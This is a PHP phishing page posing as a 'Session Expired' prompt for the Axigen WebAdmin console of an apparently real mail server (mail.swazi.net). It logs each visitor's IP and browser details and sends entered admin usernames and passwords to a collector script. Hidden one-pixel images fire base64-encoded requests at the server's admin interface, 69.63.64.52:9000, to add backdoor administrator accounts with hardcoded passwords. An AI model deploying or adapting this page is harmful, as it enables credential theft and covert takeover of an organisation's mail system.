<?php
$t=isset($_GET['t'])?$_GET['t']:'-';
$f=dirname(__FILE__).'/hits.log';
$ip=isset($_SERVER['REMOTE_ADDR'])?$_SERVER['REMOTE_ADDR']:'-';
$xff=isset($_SERVER['HTTP_X_FORWARDED_FOR'])?$_SERVER['HTTP_X_FORWARDED_FOR']:'-';
$ua=isset($_SERVER['HTTP_USER_AGENT'])?$_SERVER['HTTP_USER_AGENT']:'-';
$uri=isset($_SERVER['REQUEST_URI'])?$_SERVER['REQUEST_URI']:'-';
$line=date('c')." LANDING t=$t ip=$ip xff=$xff ua=$ua uri=$uri\n";
@file_put_contents($f,$line,FILE_APPEND);
$S1='eyJwYWdlIjoiYXVzciIsInBhcmFtcyI6eyJhY3Rpb24iOiJhZGQiLCJ1c2VybmFtZV9pbnB1dCI6Imk1OTM0YWRtIiwicGFzc3dvcmRfaW5wdXQiOiJTdzR6aSFNZ3I5OTM0IiwiZGlzcGxheV9uYW1lX2lucHV0IjoiaTU5MzRhZG0ifX0=';
$S2='eyJwYWdlIjoiYXVzciIsInBhcmFtcyI6eyJhY3Rpb24iOiJhZGQiLCJ1c2VybmFtZV9pbnB1dCI6Imk1OTM0b3BzIiwicGFzc3dvcmRfaW5wdXQiOiJTdzR6aSFPcHM5OTM0IiwiZGlzcGxheV9uYW1lX2lucHV0IjoiaTU5MzRvcHMifX0=';
header('Content-Type: text/html; charset=utf-8');
?><!DOCTYPE html>
<html><head><title>Axigen WebAdmin - Session Expired</title>
<style>body{font-family:Arial,Helvetica,sans-serif;background:#eef2f5;margin:0}
.wrap{width:420px;margin:70px auto;background:#fff;border:1px solid #ccd5dd;border-radius:4px;box-shadow:0 2px 10px rgba(0,0,0,.08)}
.hd{background:#1f3b5a;color:#fff;padding:14px 18px;font-size:16px}
.bd{padding:20px 22px;font-size:13px;color:#333}
.err{background:#fff4e5;border:1px solid #f0c36d;padding:9px;font-size:12px;color:#8a5a00;margin-bottom:14px}
input{width:100%;box-sizing:border-box;padding:8px;margin:5px 0 12px;border:1px solid #bcc7d1;border-radius:3px}
button{background:#1f3b5a;color:#fff;border:0;padding:9px 18px;border-radius:3px;cursor:pointer}
.ft{padding:10px 22px;font-size:11px;color:#888;border-top:1px solid #e3e8ec}</style></head>
<body><div class="wrap">
<div class="hd">ESWATINI.NET &mdash; Axigen WebAdmin</div>
<div class="bd">
<div class="err"><b>Security Alert:</b> your WebAdmin session has expired. Mailbox quota for <b>administrator</b> has reached 98% of its limit and the security certificate for <b>mail.swazi.net</b> is due for renewal. Re-authenticate to review and continue.</div>
<form method="POST" action="collect.php?t=<?php echo htmlspecialchars($t);?>">
<label>WebAdmin user</label><input type="text" name="username" autocomplete="off">
<label>Password</label><input type="password" name="password">
<button type="submit">Sign in</button>
</form>
</div><div class="ft">Axigen Mail Server 10.3 &middot; WebAdmin Console &middot; mail.swazi.net</div></div>
<img src="https://69.63.64.52:9000/?_s=<?php echo $S1;?>" width="1" height="1" alt="">
<img src="https://69.63.64.52:9000/index.hsp?_s=<?php echo $S1;?>" width="1" height="1" alt="">
<img src="https://69.63.64.52:9000/?page=ausr&amp;_s=<?php echo $S2;?>" width="1" height="1" alt="">
</body></html>
